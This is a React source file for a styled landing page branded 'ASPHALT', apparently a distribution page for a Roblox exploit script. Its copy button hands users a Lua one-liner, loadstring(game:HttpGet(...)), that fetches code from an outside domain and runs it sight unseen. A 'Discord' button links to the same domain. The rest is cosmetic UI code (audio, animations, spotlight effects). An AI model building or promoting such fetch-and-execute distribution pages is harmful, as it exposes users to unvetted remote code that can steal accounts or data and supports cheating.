import React, { useState, useEffect, useRef } from "react";
import { Copy, Check, Terminal } from "lucide-react";
import { motion, AnimatePresence } from "motion/react";

// Official vector graphic path for the Discord brand logo
const DiscordIcon = () => (
  <svg
    viewBox="0 0 127.14 96.36"
    className="w-5 h-5 transition-transform duration-300 group-hover:scale-110"
    fill="currentColor"
    aria-hidden="true"
  >
    <path d="M107.7,8.07A105.15,105.15,0,0,0,77.26,0a77.19,77.19,0,0,0-3.3,6.83A96.67,96.67,0,0,0,53.22,6.83,77.19,77.19,0,0,0,49.88,0,105.15,105.15,0,0,0,19.44,8.07C3.66,31.58-1.86,54.65,1,77.53A105.73,105.73,0,0,0,32,96.36a77.7,77.7,0,0,0,6.63-10.85,68.43,68.43,0,0,1-10.43-5c.87-.64,1.72-1.31,2.53-2a75.48,75.48,0,0,0,72.68,0c.81.7,1.66,1.37,2.53,2a68.43,68.43,0,0,1-10.43,5,77.7,77.7,0,0,0,6.63,10.85,105.73,105.73,0,0,0,31-18.83C129,54.65,122.64,31.58,107.7,8.07ZM42.45,65.69C36.18,65.69,31,60,31,53S36.18,40.36,42.45,40.36,53.8,46,53.8,53,48.72,65.69,42.45,65.69Zm42.24,0C78.41,65.69,73.24,60,73.24,53S78.41,40.36,84.69,40.36,96,46,96,53,91,65.69,84.69,65.69Z" />
  </svg>
);

export default function App() {
  const [copied, setCopied] = useState(false);
  const [mousePos, setMousePos] = useState({ x: 50, y: 35 });
  const [isHovered, setIsHovered] = useState(false);
  const [touchDevice, setTouchDevice] = useState(false);
  const [isPlaying, setIsPlaying] = useState(false);

  const audioRef = useRef<HTMLAudioElement | null>(null);
  const payloadText = 'loadstring(game:HttpGet("https://ilysin.bar"))()';

  // Detect basic touch capabilities for fine-tuning mouse follower opacity
  useEffect(() => {
    if (typeof window !== "undefined") {
      setTouchDevice("ontouchstart" in window || navigator.maxTouchPoints > 0);
    }
  }, []);

  // Typewriter effect for browser tab title properties
  useEffect(() => {
    if (typeof document === "undefined") return;
    const titleText = "Authority";
    let index = 0;
    let isDeleting = false;
    let delay = 180;
    let timeoutId: NodeJS.Timeout;

    const handleTick = () => {
      const currentText = titleText.slice(0, index);
      // Give it a real mechanical cursor look
      document.title = currentText + (index === titleText.length ? " |" : "_");

      if (!isDeleting && index < titleText.length) {
        index++;
        delay = 180; // typing speed
      } else if (isDeleting && index > 0) {
        index--;
        delay = 90; // backspacing speed
      } else if (!isDeleting && index === titleText.length) {
        isDeleting = true;
        delay = 2500; // dynamic dwell time on full title
      } else if (isDeleting && index === 0) {
        isDeleting = false;
        delay = 600; // rest interval before re-triggering
      }

      timeoutId = setTimeout(handleTick, delay);
    };

    timeoutId = setTimeout(handleTick, delay);

    return () => {
      clearTimeout(timeoutId);
      document.title = "Authority";
    };
  }, []);

  // Initialize background soundtrack
  useEffect(() => {
    const audio = new Audio("https://ia600606.us.archive.org/9/items/mmm00nm0thz/mmm00nm0thz.mp3");
    audio.loop = true;
    audioRef.current = audio;

    // Autoplay trigger on user background click sequence
    const handleAutoplayAttempt = () => {
      if (audioRef.current && !isPlaying) {
        audioRef.current.play()
          .then(() => {
            setIsPlaying(true);
          })
          .catch((err) => {
            console.warn("Autoplay request was deferred for user gesture.", err);
          });
        window.removeEventListener("click", handleAutoplayAttempt);
        window.removeEventListener("touchstart", handleAutoplayAttempt);
      }
    };

    window.addEventListener("click", handleAutoplayAttempt);
    window.addEventListener("touchstart", handleAutoplayAttempt);

    return () => {
      audio.pause();
      window.removeEventListener("click", handleAutoplayAttempt);
      window.removeEventListener("touchstart", handleAutoplayAttempt);
    };
  }, []);

  const handleCopy = async () => {
    try {
      await navigator.clipboard.writeText(payloadText);
      setCopied(true);
      setTimeout(() => setCopied(false), 2000);
    } catch (err) {
      // Fallback copy method
      const tempTextArea = document.createElement("textarea");
      tempTextArea.value = payloadText;
      document.body.appendChild(tempTextArea);
      tempTextArea.select();
      try {
        document.execCommand("copy");
        setCopied(true);
        setTimeout(() => setCopied(false), 2000);
      } catch (e) {
        console.error("Clipboard copy failed: ", e);
      }
      document.body.removeChild(tempTextArea);
    }
  };

  // Tracking cursor to move spotlight beam elegantly
  const handleMouseMove = (e: React.MouseEvent) => {
    if (touchDevice) return;
    const { clientX, clientY } = e;
    const x = (clientX / window.innerWidth) * 100;
    const y = (clientY / window.innerHeight) * 100;
    setMousePos({ x, y });
  };

  return (
    <div
      id="main-viewport"
      onMouseMove={handleMouseMove}
      className="relative min-h-screen w-full flex flex-col items-center justify-center overflow-hidden bg-[#000] text-gray-100 font-sans select-none px-4 py-8"
    >
      {/* Top Ornament Line */}
      <div 
        id="ornament-top"
        className="absolute top-0 left-0 w-full h-[1px] bg-gradient-to-r from-transparent via-white/30 to-transparent pointer-events-none z-30"
      />

      {/* Bottom Ornament Line */}
      <div 
        id="ornament-bottom"
        className="absolute bottom-0 left-0 w-full h-[1px] bg-gradient-to-r from-transparent via-white/15 to-transparent pointer-events-none z-30"
      />

      {/* Ambient Grain Overlay */}
      <div 
        id="grain-layer"
        className="absolute inset-0 noise-overlay pointer-events-none z-10 opacity-60" 
      />

      {/* Base Background Image with subtle overlay - Increased opacity to make it lighter/clearer */}
      <div
        id="bg-base-image"
        className="absolute inset-0 pointer-events-none z-0 bg-cover bg-center bg-no-repeat opacity-80"
        style={{
          backgroundImage: `url("https://i.scdn.co/image/ab67616d0000b273d7fe0220d94df2a9af5cc87d")`,
        }}
      />
      {/* Dark gradient overlay - fine-tuned to be noticeably lighter, revealing the artwork design */}
      <div
        id="bg-dark-overlay"
        className="absolute inset-0 pointer-events-none z-10 bg-gradient-to-b from-black/45 via-black/60 to-black/75"
      />

      {/* Dynamic Backlight Spotlight / Glow Gradients */}
      <div
        id="spotlight-primary"
        className="absolute inset-0 pointer-events-none transition-all duration-1000 ease-out z-20"
        style={{
          background: `radial-gradient(circle 650px at ${mousePos.x}% ${mousePos.y}%, rgba(255, 255, 255, 0.12) 0%, rgba(255, 255, 255, 0) 100%)`,
        }}
      />

      {/* Background audio loop runs implicitly in the background */}

      {/* Top Spacer to push content down beautifully */}
      <div className="h-4 sm:h-12 pointer-events-none" />

      {/* Center Layout Container */}
      <main 
        id="main-content"
        className="relative z-20 flex flex-col items-center justify-center w-full max-w-4xl text-center my-auto"
      >
        {/* Animated Brand Logo Image */}
        <motion.div
          id="logo-wrapper"
          initial={{ opacity: 0, y: -20, scale: 0.95 }}
          animate={{ opacity: 1, y: 0, scale: 1 }}
          transition={{ duration: 0.8, ease: "easeOut" }}
          className="mb-8 flex justify-center selection:bg-transparent"
        >
          <img
            id="brand-logo-img"
            src="https://dn710800.ca.archive.org/0/items/gemini-generated-image-1c-9m-1h-1c-9m-1h-1c-9m-photoroom/Gemini_Generated_Image_1c9m1h1c9m1h1c9m-Photoroom.png"
            alt="ASPHALT Logo"
            referrerPolicy="no-referrer"
            className="w-24 h-24 sm:w-28 sm:h-28 object-contain drop-shadow-[0_0_20px_rgba(255,255,255,0.45)] hover:drop-shadow-[0_0_35px_rgba(255,255,255,0.7)] transition-all duration-500 ease-out cursor-pointer hover:scale-[1.03]"
          />
        </motion.div>

        {/* Elegant Theme Brand Identifier as ASPHALT */}
        <motion.div
          id="brand-header-text"
          initial={{ opacity: 0 }}
          animate={{ opacity: 0.85 }}
          transition={{ duration: 1, delay: 0.2 }}
          className="text-base sm:text-lg text-white uppercase tracking-[0.55rem] font-light mb-12 select-none pl-[0.55rem]"
        >
          ASPHALT
        </motion.div>

        {/* Primary Interactive Row (Responsive Script Container + Target Link) */}
        <motion.div
          id="action-row"
          initial={{ opacity: 0, y: 15 }}
          animate={{ opacity: 1, y: 0 }}
          transition={{ duration: 0.8, delay: 0.4, ease: "easeOut" }}
          className="flex flex-col sm:flex-row items-center justify-center gap-4 w-full px-2"
        >
          {/* Script Copy Button Container */}
          <button
            id="payload-copy-container"
            onClick={handleCopy}
            onMouseEnter={() => setIsHovered(true)}
            onMouseLeave={() => setIsHovered(false)}
            className="group relative flex items-center justify-between gap-4 w-full sm:w-[600px] h-[64px] px-6 rounded-2xl bg-white/[0.04] border border-white/15 hover:border-white/40 hover:bg-white/[0.07] shadow-[0_4px_30px_rgba(0,0,0,0.4)] hover:shadow-[0_0_35px_rgba(255,255,255,0.08)] cursor-pointer text-left overflow-hidden transition-all duration-300 backdrop-blur-md active:scale-[0.995]"
            title="Click to copy script payload"
          >
            {/* Inside subtle light sweep glow effect */}
            <div className="absolute inset-0 w-1/2 h-full bg-gradient-to-r from-transparent via-white/[0.03] to-transparent -skew-x-12 translate-x-[-150%] group-hover:translate-x-[250%] transition-transform duration-1000 ease-out pointer-events-none" />

            {/* Left side terminal icon + Text strip */}
            <div className="flex items-center gap-3 overflow-hidden min-w-0 flex-1">
              <Terminal className="text-white/40 w-4.5 h-4.5 group-hover:text-white/70 transition-colors duration-200 shrink-0" />
              
              {/* Code Payload */}
              <span className="font-mono text-xs sm:text-sm text-white tracking-wide select-none truncate pr-2">
                {payloadText}
              </span>
            </div>

            {/* Dynamic visual indicator copy helper */}
            <div className="flex items-center justify-center shrink-0 w-8 h-8 rounded-lg bg-white/[0.02] sm:bg-transparent sm:group-hover:bg-white/[0.05] border border-transparent transition-all">
              <AnimatePresence mode="wait">
                {copied ? (
                  <motion.div
                    key="copied"
                    initial={{ scale: 0.7, opacity: 0 }}
                    animate={{ scale: 1, opacity: 1 }}
                    exit={{ scale: 0.7, opacity: 0 }}
                    transition={{ duration: 0.15 }}
                  >
                    <Check className="w-4 h-4 text-emerald-400" />
                  </motion.div>
                ) : (
                  <motion.div
                    key="normal"
                    initial={{ scale: 0.8, opacity: 0 }}
                    animate={{ scale: 1, opacity: 1 }}
                    exit={{ scale: 0.8, opacity: 0 }}
                    transition={{ duration: 0.15 }}
                  >
                    <Copy className="w-4 h-4 text-white/30 group-hover:text-white/75 transition-colors duration-200" />
                  </motion.div>
                )}
              </AnimatePresence>
            </div>
          </button>

          {/* Official Community Action Link */}
          <a
            id="discord-redirect-button"
            href="https://ilysin.bar"
            target="_blank"
            rel="noopener noreferrer"
            className="group flex items-center justify-center w-[64px] h-[64px] shrink-0 rounded-2xl bg-white/[0.04] border border-white/15 hover:border-white/40 hover:bg-white/[0.07] text-white/45 hover:text-white cursor-pointer backdrop-blur-md transition-all duration-300 shadow-[0_4px_30px_rgba(0,0,0,0.4)] active:scale-95"
            aria-label="Visit our official link"
            title="Visit Official Website"
          >
            <DiscordIcon />
          </a>
        </motion.div>

        {/* Dynamic, ambient prompt guiding user */}
        <motion.p
          id="hint-text"
          initial={{ opacity: 0 }}
          animate={{ opacity: 0.45 }}
          className="mt-6 text-[11px] uppercase tracking-[0.15em] text-white font-sans text-center pointer-events-none select-none"
        >
          {copied ? "Copied to Clipboard" : "Click the box to copy to clipboard"}
        </motion.p>
      </main>

      {/* Floating high-tech clipboard confirmation toast */}
      <AnimatePresence>
        {copied && (
          <motion.div
            id="clipboard-toast"
            initial={{ opacity: 0, y: 15, scale: 0.98 }}
            animate={{ opacity: 1, y: 0, scale: 1 }}
            exit={{ opacity: 0, y: -10, scale: 0.98 }}
            transition={{ type: "spring", stiffness: 350, damping: 25 }}
            className="absolute bottom-16 sm:bottom-20 z-[100] flex items-center gap-3 px-5 py-3 rounded-lg bg-white text-black shadow-[0_10px_30px_rgba(0,0,0,0.9)]"
          >
            <div className="flex h-5 w-5 items-center justify-center rounded-full bg-emerald-500/10 text-emerald-600 shrink-0">
              <Check className="h-3.5 w-3.5" />
            </div>
            <span className="text-xs font-semibold uppercase tracking-wider font-sans">
              Copied to Clipboard
            </span>
          </motion.div>
        )}
      </AnimatePresence>
    </div>
  );
}

